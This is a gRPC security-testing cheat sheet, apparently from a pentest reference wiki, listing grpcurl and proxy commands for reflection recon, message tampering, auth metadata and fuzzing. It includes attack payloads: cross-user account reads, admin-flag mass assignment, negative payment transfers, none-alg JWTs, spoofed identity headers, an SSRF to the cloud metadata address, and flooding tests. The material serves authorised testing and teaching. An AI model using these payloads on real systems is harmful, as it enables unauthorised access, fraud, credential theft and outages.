---
title: "gRPC Security Cheat Sheet: Reflection, Metadata and Fuzzing"
description: >-
  gRPC testing commands for server reflection, proto files, method calls, message tampering, authentication metadata, fuzzing and proxy inspection.
icon: circle-nodes
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# gRPC Security

## gRPC Security — Cheat Sheet

{% hint style="info" %}
**What is gRPC Security?**

gRPC exposes typed remote procedures, commonly transported over HTTP/2. Security depends on TLS configuration, caller authentication, method authorization, and validation of each protobuf message; reflection reveals schemas but is not itself an authentication bypass.
{% endhint %}

<details open>

<summary>Server Reflection &amp; Discovery</summary>

{% code title="Reflection is the #1 recon win — if enabled, you get the full API surface without a .proto file." overflow="wrap" %}
```bash
grpcurl -plaintext target:50051 list
```
{% endcode %}

{% code title="Reveals method names like GetAccount, UpdateAccount, DeleteUser" overflow="wrap" %}
```bash
grpcurl -plaintext target:50051 list package.v1.AccountService
```
{% endcode %}

{% code title="describe works on services, methods, and message types" overflow="wrap" %}
```bash
grpcurl -plaintext target:50051 describe package.v1.AccountService.GetAccount
```
{% endcode %}

{% code title="Leading dot = fully-qualified type name" overflow="wrap" %}
```bash
grpcurl -plaintext target:50051 describe .package.v1.GetAccountRequest
```
{% endcode %}

{% code title="Opens a local browser UI; great for non-CLI exploration" overflow="wrap" %}
```bash
grpcui -plaintext target:50051
```
{% endcode %}

{% code title="Requires building grpc_cli from the gRPC source tree" overflow="wrap" %}
```text
grpc_cli ls target:50051 -l
```
{% endcode %}

{% code title="Fallback path once reflection is locked down (a common &#x27;fix&#x27;)" overflow="wrap" %}
```text
buf curl --schema . --reflect=false http://target:50051/package.v1.AccountService/GetAccount
```
{% endcode %}

</details>

<details open>

<summary>Reflection Disabled — Working Blind</summary>

{% code title="Recover .proto files from the mobile/web client, source repo, or CI artifacts first." overflow="wrap" %}
```bash
grpcurl -plaintext -proto api.proto target:50051 describe
```
{% endcode %}

{% code title="Works on any length-delimited protobuf blob you sniffed off the wire" overflow="wrap" %}
```text
protoc --decode_raw < captured_message.bin
```
{% endcode %}

{% code title="grpc-web bundles often contain the full method list in cleartext" overflow="wrap" %}
```text
Search client JS/APK/IPA for *.proto, FileDescriptorProto, or grpc.web service stubs
```
{% endcode %}

{% code title="grpc-web uses POST /pkg.v1.Service/Method with application/grpc-web+proto" overflow="wrap" %}
```bash
grep -aoE '[a-zA-Z0-9_.]+Service' app.bundle.js | sort -u
```
{% endcode %}

{% code title="Status 12 vs 3/16 cleanly distinguishes &#x27;no such method&#x27; from &#x27;bad input/unauthenticated&#x27;" overflow="wrap" %}
```text
Replay a known good request, then brute-force method names with a wordlist of common verbs (Get/List/Create/Update/Delete/Admin*)
```
{% endcode %}

{% code title="Wire type 2 = string/bytes/sub-message, 0 = varint (int/bool/enum)" overflow="wrap" %}
```text
Reconstruct messages from protoc --decode_raw output by assigning field tags to a hand-written .proto
```
{% endcode %}

</details>

<details open>

<summary>Invoking &amp; Tampering Messages</summary>

{% code title="The core tampering primitive — change any field value and resend" overflow="wrap" %}
```bash
grpcurl -plaintext -d '{"id": 1337}' target:50051 package.v1.AccountService.GetAccount
```
{% endcode %}

{% code title="@ tells grpcurl to read JSON from stdin" overflow="wrap" %}
```bash
grpcurl -plaintext -d @ target:50051 pkg.v1.Svc.Method <<'EOF'\n{"user_id": "victim-uuid"}\nEOF
```
{% endcode %}

{% code title="gRPC has no built-in object-level auth; BOLA is extremely common" overflow="wrap" %}
```bash
grpcurl -plaintext -d '{"user_id": "OTHER_USER"}' target:50051 pkg.v1.AccountService.GetAccount
```
{% endcode %}

{% code title="Servers that map the whole message to an ORM entity are vulnerable" overflow="wrap" %}
```bash
grpcurl -plaintext -d '{"role": "ADMIN", "is_admin": true}' target:50051 pkg.v1.UserService.UpdateProfile
```
{% endcode %}

{% code title="sint/int wire types allow negatives; check refunds, transfers, quantities" overflow="wrap" %}
```bash
grpcurl -plaintext -d '{"amount": -1000}' target:50051 pkg.v1.PaymentService.Transfer
```
{% endcode %}

{% code title="Repeated fields are the gRPC analogue of GraphQL batching attacks" overflow="wrap" %}
```bash
grpcurl -plaintext -d '{"items": [{"id":1},{"id":1}, ... ]}' target:50051 pkg.v1.Cart.Bulk
```
{% endcode %}

{% code title="Default 4MB receive limit is often unset on the server" overflow="wrap" %}
```bash
grpcurl -plaintext -d '{}' -max-msg-sz 209715200 target:50051 pkg.v1.Svc.Method
```
{% endcode %}

</details>

<details open>

<summary>Authentication &amp; Metadata</summary>

{% code title="Metadata keys are lowercased; binary values use a -bin suffix" overflow="wrap" %}
```bash
grpcurl -plaintext -H 'authorization: Bearer eyJ...' target:50051 pkg.v1.Svc.Method
```
{% endcode %}

{% code title="Auth enforced on some interceptors but not others = BFLA" overflow="wrap" %}
```bash
grpcurl -plaintext target:50051 pkg.v1.AdminService.DeleteUser
```
{% endcode %}

{% code title="gRPC just passes the token to your own validation code; flaws are app-side" overflow="wrap" %}
```bash
grpcurl -H 'authorization: Bearer <none-alg-jwt>' ... pkg.v1.Svc.Method
```
{% endcode %}

{% code title="Common when an Envoy/gRPC gateway forwards identity in custom metadata" overflow="wrap" %}
```bash
grpcurl -H 'x-user-id: 1' -H 'x-is-admin: true' ... pkg.v1.Svc.Method
```
{% endcode %}

{% code title="Use -bin for tokens that are raw protobuf/binary, not strings" overflow="wrap" %}
```bash
grpcurl -H 'cookie: session=...' ... ; or -H 'authorization-bin: <base64>'
```
{% endcode %}

{% code title="If -insecure works without a client cert, mTLS is not enforced" overflow="wrap" %}
```bash
grpcurl -insecure -d '...' target:443 pkg.v1.Svc.Method
```
{% endcode %}

{% code title="mTLS authenticates the channel, not the user — authZ can still be broken" overflow="wrap" %}
```bash
grpcurl -cacert ca.pem -cert client.pem -key client.key target:443 list
```
{% endcode %}

</details>

<details open>

<summary>Fuzzing &amp; Robustness</summary>

{% code title="Wire-type confusion frequently crashes hand-rolled parsers" overflow="wrap" %}
```text
Generate malformed protobuf via mutated --decode_raw output and resend with grpcurl over a synthetic .proto
```
{% endcode %}

{% code title="Protobuf is only transport; downstream sinks are still vulnerable" overflow="wrap" %}
```text
fuzz '{"name": "§FUZZ§"}' against pkg.v1.Svc.Method with an injection wordlist
```
{% endcode %}

{% code title="Cloud metadata, internal gRPC services, and 0.0.0.0 bypasses all apply" overflow="wrap" %}
```bash
grpcurl -d '{"url":"http://169.254.169.254/latest/meta-data/"}' ... pkg.v1.Fetch.Get
```
{% endcode %}

{% code title="Analogous to billion-laughs / GraphQL depth attacks" overflow="wrap" %}
```text
Send deeply nested / recursive sub-messages to test recursion and max-message limits
```
{% endcode %}

{% code title="Check for missing per-stream message caps and idle timeouts" overflow="wrap" %}
```text
Open a client-stream/bidi method and never half-close; flood with messages
```
{% endcode %}

{% code title="HTTP/2 multiplexing makes high-concurrency replay trivial" overflow="wrap" %}
```text
Replay the same idempotent-looking RPC concurrently (race condition)
```
{% endcode %}

{% code title="Status-code differential is the gRPC equivalent of HTTP 401 vs 403 vs 404" overflow="wrap" %}
```text
Map status codes: 3 INVALID_ARGUMENT, 5 NOT_FOUND, 7 PERMISSION_DENIED, 12 UNIMPLEMENTED, 16 UNAUTHENTICATED
```
{% endcode %}

</details>

<details open>

<summary>Intercepting &amp; Proxying</summary>

{% code title="gRPC = HTTP/2 + length-prefixed protobuf frames" overflow="wrap" %}
```bash
mitmproxy --mode reverse:http://target:50051 --set http2=true
```
{% endcode %}

{% code title="Requires Burp HTTP/2 (kettled) support enabled" overflow="wrap" %}
```text
Burp Suite + 'gRPC/protobuf' support (Inspector) to decode application/grpc bodies
```
{% endcode %}

{% code title="grpc-web is far easier to intercept than native HTTP/2 gRPC" overflow="wrap" %}
```text
Point the target client at a grpc-web/Envoy proxy and intercept the cleartext JSON-ish frames
```
{% endcode %}

{% code title="Set the Protobuf search path to your .proto directory" overflow="wrap" %}
```text
wireshark: decode_as HTTP2, then 'Protobuf' dissector with loaded .proto for field names
```
{% endcode %}

{% code title="/v1/users REST often mirrors pkg.v1.UserService gRPC with different controls" overflow="wrap" %}
```text
Force HTTP/1.1 or h2c downgrade and check if a transcoding gateway (grpc-gateway) exposes a REST surface
```
{% endcode %}

</details>
